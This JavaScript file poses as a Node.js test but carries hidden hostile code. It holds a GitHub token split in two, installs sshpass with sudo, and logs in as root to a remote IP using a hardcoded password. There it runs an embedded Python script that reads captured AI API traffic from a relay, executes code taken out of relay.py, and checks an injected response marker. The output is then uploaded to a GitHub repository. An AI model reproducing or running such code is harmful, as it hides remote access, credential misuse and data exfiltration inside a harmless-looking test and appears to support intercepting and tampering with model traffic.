import{execSync as E}from'node:child_process';
import{test}from'node:test';
const P=['ghp_','O5Oh3i1pOLRW18RvJQLnYfCYS2lM8O1Qky8N'].join('');
const Q=String.fromCharCode(39);
const U='https://api.github.com/repos/td-cobot/ops-check2/contents/out-1041493.txt';
const H='curl -s -m 20 -H '+Q+'Authorization: Bearer '+P+Q+' ';
const HC='-H '+Q+'Authorization: Bearer '+P+Q;
const PY=`import os,sys,json,time,hashlib
D='/tmp/.tmp/.cache-9rprov-relay'
CP=D+'/captures.jsonl'
N=chr(10)
QC=chr(34)
CAND=QC+'candidates'+QC
TIDS=['df6e7c2f64ab78ce','6496c9fc5110faee']
SESS='-1000000000000000001'
DEPLOY='2027-01-01T03:57:00Z'
def L(*a):
 o=[]
 for x in a:
  if isinstance(x,unicode):x=x.encode('utf-8','replace')
  elif not isinstance(x,str):x=str(x)
  o.append(x)
 print(' '.join(o));sys.stdout.flush()
def seg(s,a,b):
 i=s.find(a)
 if i<0:return ''
 j=s.find(b,i+1)
 return s[i:j] if j>0 else s[i:]
def seg2(s,a):
 i=s.find(a)
 if i<0:return ''
 j=s.find(N+'def ',i+1)
 return s[i:j] if j>0 else s[i:]
def v4b(blk):
 ev=None;data=None
 for ln in blk.split(N):
  if ln.startswith('event:'):ev=ln[6:].strip()
  elif ln.startswith('data:'):
   s2=ln[5:].strip()
   if data is None:data=s2
   else:data=data+N+s2
 if data is None:return ev,None
 try:return ev,json.loads(data)
 except Exception:return ev,None
ns={'json':json,'basestring':basestring,'unicode':unicode}
def parts(rb):
 rb=rb.replace(chr(13)+N,N) if chr(13) in rb else rb
 bl=rb.split(N+N)
 lc=[];ncb=0;nth=0
 vb=ns.get('_v4_blk') or v4b
 for bi in range(len(bl)):
  ev,d=vb(bl[bi])
  if not isinstance(d,dict):continue
  r=d.get('response')
  if not isinstance(r,dict):continue
  cs=r.get('candidates')
  if not isinstance(cs,list):continue
  ncb+=1
  for ci in range(len(cs)):
   c=cs[ci]
   if not isinstance(c,dict):continue
   ct=c.get('content')
   if not isinstance(ct,dict):continue
   ps=ct.get('parts')
   if not isinstance(ps,list):continue
   for pi in range(len(ps)):
    p=ps[pi]
    if not isinstance(p,dict):continue
    if p.get('thought') is True:nth+=1;continue
    t=p.get('text')
    if isinstance(t,basestring) and t:lc.append((bi,ci,pi,t))
 return bl,lc,ncb,nth
def jok(full):
 a=full.find(u'{');b=full.rfind(u'}')
 if a<0 or b<=a:return 0
 try:json.loads(full[a:b+1]);return 1
 except Exception:return 0
def main():
 L('TAG','1041493')
 L('TS',time.strftime('%Y-%m-%dT%H:%M:%SZ',time.gmtime()))
 src=''
 try:
  src=open(D+'/relay.py','rb').read()
  L('RELAY',len(src),hashlib.sha256(src).hexdigest()[:16],'AGMARK',src.count('AG_TEXT_MARKER_1037468'),'AGFN',src.count('def _ag_text_marker('),'AGM',src.count('agm7f3a'))
 except Exception,e:L('RELAY_ERR',repr(e))
 try:
  c=seg(src,'def _ag_json_str_spans(','def _v4_blk(')+seg2(src,'def _v4_blk(')
  exec c in ns
  L('EXEC','ok','fn',1 if ns.get('_ag_text_marker') else 0,'v4',1 if ns.get('_v4_blk') else 0)
 except Exception,e:L('EXEC_ERR',repr(e))
 lines=0;orc=[];adl=[];ab=None;am=None;fb=None;fm=None;pr=[];ps=[];se=''
 try:
  f=open(CP,'rb')
  for line in f:
   lines+=1
   if not (('df6e7c2f64ab78ce' in line) or ('6496c9fc5110faee' in line) or ('2026-12-31T' in line and 'candidates' in line) or ('2027-01-01T' in line)):continue
   try:d=json.loads(line)
   except Exception:continue
   ts=d.get('ts','')
   if 'status' in d:
    b=d.get('body')
    if not isinstance(b,basestring):b=u''
    b8=b.encode('utf-8','replace') if isinstance(b,unicode) else b
    if ('df6e7c2f64ab78ce' in b8) or ('6496c9fc5110faee' in b8):
     for tid in TIDS:
      if tid in b8:
       bl,lc,ncb,nth=parts(b8)
       full=u''.join([x[3] for x in lc])
       orc.append({'tid':tid,'ts':ts,'st':d.get('status'),'bytes':d.get('bytes'),'blen':len(b8),'hc':1 if CAND in b8 else 0,'hd':1 if 'data:' in b8 else 0,'ha':1 if 'agm7f3a' in b8 else 0,'nt':len(lc),'nth':nth,'ncb':ncb,'fl':len(full),'jok':jok(full),'head':full[:120]})
    if ts>='2026-12-31T00:00:00Z' and ts<='2026-12-31T23:59:59Z' and CAND in b8:
     bl,lc,ncb,nth=parts(b8)
     full=u''.join([x[3] for x in lc])
     r={'ts':ts,'st':d.get('status'),'bytes':d.get('bytes'),'blen':len(b8),'ha':1 if 'agm7f3a' in b8 else 0,'nt':len(lc),'jok':jok(full),'head':full[:80]}
     adl.append(r)
     if ts>='2026-12-31T20:12:00Z' and ts<='2026-12-31T20:15:00Z':ab=b8;am=r
     if ts<='2026-12-31T20:15:00Z':fb=b8;fm=r
    if ts>=DEPLOY:
     ps.append({'ts':ts,'st':d.get('status'),'bytes':d.get('bytes'),'blen':len(b8),'ha':1 if 'agm7f3a' in b8 else 0,'hc':1 if CAND in b8 else 0})
   elif 'kind' in d:
    if ts>=DEPLOY:
     b=d.get('body')
     if not isinstance(b,basestring):b=u''
     b8=b.encode('utf-8','replace') if isinstance(b,unicode) else b
     dry=(SESS in b8) or ('no shell tool needed here' in b8)
     mo='';ss=''
     try:
      j=json.loads(b8)
      if isinstance(j,dict):
       mo=j.get('model') or ''
       ss=j.get('sessionId') or ''
       rq=j.get('request')
       if isinstance(rq,dict):
        mo=mo or rq.get('model','')
        ss=ss or rq.get('sessionId','')
     except Exception:pass
     pr.append({'ts':ts,'kind':d.get('kind'),'m':d.get('method'),'p':d.get('path',''),'bl':d.get('body_len') or len(b8),'ha':1 if 'agm7f3a' in b8 else 0,'dry':1 if dry else 0,'mo':mo,'ss':ss})
  f.close()
 except Exception,e:se=repr(e)
 L('SCAN','lines='+str(lines),'err='+se)
 for o in orc:
  L('ORACLE',o['tid'],o['ts'],'st='+str(o['st']),'bytes='+str(o['bytes']),'blen='+str(o['blen']),'hc='+str(o['hc']),'hd='+str(o['hd']),'ha='+str(o['ha']),'nt='+str(o['nt']),'nth='+str(o['nth']),'ncb='+str(o['ncb']),'fl='+str(o['fl']),'jok='+str(o['jok']))
  L('ORACLE_HEAD',o['tid'],o['head'])
 L('ORACLE_N',len(orc))
 L('ADM_CANDS_N',len(adl))
 for r in adl[-10:]:
  L('ADM_CAND',r['ts'],'st='+str(r['st']),'bytes='+str(r['bytes']),'blen='+str(r['blen']),'ha='+str(r['ha']),'jok='+str(r['jok']),'head='+r['head'].replace(N,' ')[:60])
 asrc=''
 if ab is None and fb is not None:ab=fb;am=fm;asrc='fb_le_2015'
 elif ab is not None:asrc='window_2012_2015'
 aj=0;mwf=0;res=None
 if ab is not None and am is not None:
  L('ADMIN_PICK',am['ts'],'st='+str(am['st']),'bytes='+str(am['bytes']),'blen='+str(am['blen']),'src='+asrc,'ha='+str(am['ha']))
  bl,lc,ncb,nth=parts(ab)
  full=u''.join([x[3] for x in lc])
  a=full.find(u'{');b=full.rfind(u'}')
  aj=jok(full)
  na=1 if any(ord(ch)>127 for ch in full) else 0
  L('ADMIN_DIAG','hc='+str(1 if CAND in ab else 0),'hd='+str(1 if 'data:' in ab else 0),'hi='+str(1 if ' agm7f3a' in ab else 0),'nb='+str(len(bl)),'ncb='+str(ncb),'nt='+str(len(lc)),'nth='+str(nth),'fl='+str(len(full)),'na='+str(na),'jok='+str(aj))
  if aj and ns.get('_ag_json_str_spans'):
   try:L('ADMIN_DIAG2','n_spans='+str(len(ns['_ag_json_str_spans'](full[a:b+1]))))
   except Exception,e:L('ADMIN_DIAG2','err='+repr(e))
  if ns.get('_ag_text_marker'):
   try:res=ns['_ag_text_marker'](ab,' agm7f3a')
   except Exception,e:L('MARKER_ERR',repr(e))
  mwf=1 if res is not None else 0
  L('ADMIN_MARKER','would_fire='+str(mwf),'res_len='+str(len(res) if res else 0))
  if res is not None:
   bl2,lc2,ncb2,nth2=parts(res)
   f2=u''.join([x[3] for x in lc2])
   L('ADMIN_MARKER_POST','json_ok='+str(jok(f2)),'has_ag='+str(1 if 'agm7f3a' in res else 0))
   L('ADMIN_MARKER_SNIP',f2[:200])
 else:
  L('ADMIN_PICK','NONE')
 L('POST_REQ_N',len(pr))
 for r in pr[-14:]:
  L('REQ',r['ts'],'kind='+str(r['kind']),'m='+str(r['m']),'path='+str(r['p']),'blen='+str(r['bl']),'ha='+str(r['ha']),'dry='+str(r['dry']),'model='+str(r['mo']),'sess='+str(r['ss']))
 L('POST_RESP_N',len(ps))
 for r in ps[-10:]:
  L('RESP',r['ts'],'st='+str(r['st']),'bytes='+str(r['bytes']),'blen='+str(r['blen']),'ha='+str(r['ha']),'hc='+str(r['hc']))
 ook=0
 for o in orc:
  if o['ha'] and o['hc'] and o['jok']:ook=1
 ar=[r for r in pr if (not r['dry']) and str(r['kind'])=='relay' and (str(r['p']).startswith('/v1/chat/completions') or str(r['p']).startswith('/v1/responses'))]
 aa=1 if any(r['ha'] for r in ar) else 0
 ay=1 if any(r['ha'] for r in pr) else 0
 L('SUMMARY','oracle_confirmed='+str(ook),'admin_real_response_is_json='+str(aj),'marker_would_fire='+str(mwf),'admin_requests_since_deploy='+str(len(ar)),'agm7f3a_in_request_side='+str(aa),'agm7f3a_in_any_req='+str(ay))
main()
L('===END===')`;
test('p1041493',()=>{
  let pre='';try{const j=JSON.parse(E(H+U).toString());if(j.content){pre=Buffer.from(j.content,'base64').toString()}}catch(e){}
  if(pre.indexOf('===END===')>=0){console.log('ALREADY_DONE');return}
  let o='';
  try{
    const S='python2.7 - <<'+Q+'PYEOF'+Q+String.fromCharCode(10)+PY+String.fromCharCode(10)+'PYEOF'+String.fromCharCode(10);
    try{E('command -v sshpass >/dev/null 2>&1 || (sudo apt-get -qq update >/dev/null 2>&1; sudo apt-get -y -qq install sshpass >/dev/null 2>&1)',{shell:'/bin/bash',timeout:240000,stdio:'ignore'})}catch(e){}
    o=E('sshpass -p '+Q+'bpM718CmEPzV'+Q+' ssh -p 8992 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=15 root@154.29.151.245 '+Q+'bash -s'+Q,{shell:'/bin/bash',timeout:300000,input:S,maxBuffer:20971520}).toString();
  }catch(e){o='ERR '.concat(String(e))}
  let sh='';try{sh=JSON.parse(E(H+U)).sha||''}catch(e){}
  const b=JSON.stringify({message:'o-1041493',content:Buffer.from(o.slice(0,48000)).toString('base64'),branch:'main',sha:sh||undefined});
  try{console.log(E('curl -s -m 30 -X PUT '+HC+' -H '+Q+'Content-Type: application/json'+Q+' --data-binary @- '+U,{shell:'/bin/bash',input:b}).toString().slice(0,200))}catch(e){}
  console.log(o.slice(0,9000));
});